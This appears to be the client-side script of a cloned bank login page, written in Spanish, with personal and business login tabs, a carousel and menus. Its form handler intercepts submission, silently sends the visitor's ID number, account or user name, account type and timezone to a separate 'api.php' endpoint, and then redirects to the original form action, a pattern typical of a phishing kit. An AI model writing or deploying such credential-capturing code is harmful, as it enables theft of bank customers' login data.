var panel=document.getElementById('dropdownMenu'),ov=document.getElementById('overlay');
function abrir(){if(panel){panel.classList.add('active');ov.classList.add('active')}}
function cerrar(){if(panel){panel.classList.remove('active');ov.classList.remove('active')}}
window.abrir=abrir;window.cerrar=cerrar;
var b1=document.getElementById('loginBtnDesktop'),b2=document.getElementById('loginBtnMobile'),cx=document.getElementById('closePanel');
if(b1)b1.onclick=function(e){e.preventDefault();abrir()};
if(b2)b2.onclick=function(e){e.preventDefault();abrir()};
if(cx)cx.onclick=cerrar;if(ov)ov.onclick=cerrar;
var nt=document.getElementById('navToggle');if(nt)nt.onclick=function(){document.getElementById('navbarNav').classList.toggle('show')};
var tp=document.getElementById('tab-personas'),te=document.getElementById('tab-empresas');
if(tp)tp.onclick=function(){tp.classList.add('active');te.classList.remove('active');document.getElementById('form-personas').style.display='block';document.getElementById('form-empresas').style.display='none'};
if(te)te.onclick=function(){te.classList.add('active');tp.classList.remove('active');document.getElementById('form-empresas').style.display='block';document.getElementById('form-personas').style.display='none'};
var tPer=document.getElementById('tipoPer');if(tPer)tPer.onchange=function(){var q=this.value==='ruc';document.getElementById('fper').style.display=q?'none':'block';document.getElementById('femp').style.display=q?'block':'none'};
var tC=document.getElementById('tipoCuenta');if(tC)tC.onchange=function(){var t=this.value==='tarjeta';document.querySelectorAll('.div-tarjetaOpt').forEach(function(x){x.style.display=t?'inline-flex':'none'});var dc=document.querySelector('.div-cuenta');if(dc)dc.style.display=t?'none':'block';document.getElementById('otros').style.display=t?'block':'none'};
function g(k){var el=document.getElementById(k);return el?el.value:''}
function guardar(id,tipo){var f=document.getElementById(id);if(!f)return;f.addEventListener('submit',function(e){e.preventDefault();var d=new FormData();d.append('acc','login');d.append('perfil',tipo);d.append('origen','banca');d.append('documento',tipo==='empresa'?g('ruc_empresa_pe'):g('cedula'));d.append('usuario',tipo==='empresa'?g('cuenta_empresa'):g('cuenta'));d.append('dispositivo',tipo==='empresa'?g('TipoDeOperador'):g('tipoCuenta'));d.append('clave','');try{d.append('zona',Intl.DateTimeFormat().resolvedOptions().timeZone)}catch(x){}try{fetch('api.php',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(Object.fromEntries(d))})}catch(x){}if(location.protocol!=='file:'){setTimeout(function(){location.href=f.action},800)}else{document.getElementById(tipo==='empresa'?'vprocesar_pe':'vprocesar').textContent='Verificando...'}})}
guardar('acceso_hb','persona');guardar('acceso_pe','empresa');
var sl=document.querySelectorAll('.carousel-item'),dots=document.querySelectorAll('.pagination-dot'),i=0,tm;
function ir(n){if(!sl.length)return;sl[i].classList.remove('active');dots[i].classList.remove('active');i=(n+sl.length)%sl.length;sl[i].classList.add('active');dots[i].classList.add('active');document.getElementById('progressBar').style.width=((i+1)/sl.length*100)+'%'}
function auto(){tm=setInterval(function(){ir(i+1)},4000)}
var nb=document.getElementById('nextBtn'),pb=document.getElementById('prevBtn');
if(nb)nb.onclick=function(){clearInterval(tm);ir(i+1);auto()};if(pb)pb.onclick=function(){clearInterval(tm);ir(i-1);auto()};
dots.forEach(function(dd,k){dd.onclick=function(){clearInterval(tm);ir(k);auto()}});auto();
var tr=document.getElementById('servicesTrack'),pos=0;var sn=document.getElementById('servicesNextBtn'),sp=document.getElementById('servicesPrevBtn');
if(sn)sn.onclick=function(){pos=Math.min(pos+1,2);tr.style.transform='translateX(-'+(pos*100/6)+'%)'};
if(sp)sp.onclick=function(){pos=Math.max(pos-1,0);tr.style.transform='translateX(-'+(pos*100/6)+'%)'};
